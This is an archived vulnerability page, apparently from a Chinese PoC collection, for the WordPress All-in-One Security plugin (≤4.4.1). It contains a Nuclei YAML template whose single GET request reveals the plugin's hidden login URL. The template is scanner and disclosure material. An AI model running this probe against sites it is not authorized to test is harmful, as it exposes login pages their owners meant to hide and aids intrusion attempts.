---
title: 'wp-security-hidden-login-exposure: WordPress All-in-One Security <=4.4.1 - Hidden Login Page Exposure'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress All-in-One Security
published: '2025-11-21'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-security-hidden-login-exposure.yaml
biupoc_url: https://poc.biu.life/ti/B_rDwo2jufhrMW-CCIPAYM2ezTp_5Ys_gbIljuJK4MYarqxdr1rods9PCaDTItRRxMNj7VI_WDfCIq_o0TJYwhIxInTknuPIDD9Kd_T6KaTglvw4SLz0U45TWEKL1fJ0Vfs341SbI0NtgwSk4g
references:
- https://wpscan.com/vulnerability/467673ad-d0ad-46a3-80c7-8ebb3813a4b3/
- https://github.com/projectdiscovery/nuclei-templates/issues/4334
- https://s4e.io/tools/wordpress-all-in-one-security-hidden-login-page-exposure-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/releases
---

# wp-security-hidden-login-exposure: WordPress All-in-One Security <=4.4.1 - Hidden Login Page Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/B_rDwo2jufhrMW-CCIPAYM2ezTp_5Ys_gbIljuJK4MYarqxdr1rods9PCaDTItRRxMNj7VI_WDfCIq_o0TJYwhIxInTknuPIDD9Kd_T6KaTglvw4SLz0U45TWEKL1fJ0Vfs341SbI0NtgwSk4g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress All-in-One Security
- **收录日期**：2025-11-21
- **PoC 状态**：Public

## 描述

WordPress All-in-One Security plugin through 4.4.1 contains an exposure of the actual URL of the "hidden login page" feature.

## PoC

```yaml
id: wp-security-hidden-login-exposure

info:
  name: WordPress All-in-One Security <=4.4.1 - Hidden Login Page Exposure
  author: theamanrawat
  severity: medium
  description: |
    WordPress All-in-One Security plugin through 4.4.1 contains an exposure of the actual URL of the "hidden login page" feature.
  remediation: Upgrade to 4.4.2 or later.
  reference:
    - https://wpscan.com/vulnerability/467673ad-d0ad-46a3-80c7-8ebb3813a4b3/
    - https://wordpress.org/plugins/all-in-one-wp-security-and-firewall
  metadata:
    verified: true
    max-request: 1
  tags: wp-plugin,exposure,wordpress,wp,wpscan,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?aiowpsec_do_log_out=1&al_additional_data=1"

    host-redirects: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Username or Email Address"
          - "wp_attempt_focus"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008e2120d6e59869f4c4066bd9de7cc87f8b875210651db5a585bd9f5f733f869302204b2931065f638066dab0b350b3957b49869b32b0a3e715c9c80d87168922a885:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-security-hidden-login-exposure-wordpress-all-in-one-security-4-4-1-hidden-login-page-ex.yaml`](../../pocs/2025/2025_wp-security-hidden-login-exposure-wordpress-all-in-one-security-4-4-1-hidden-login-page-ex.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-security-hidden-login-exposure.yaml
- https://wpscan.com/vulnerability/467673ad-d0ad-46a3-80c7-8ebb3813a4b3/
- https://github.com/projectdiscovery/nuclei-templates/issues/4334
- https://s4e.io/tools/wordpress-all-in-one-security-hidden-login-page-exposure-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/releases
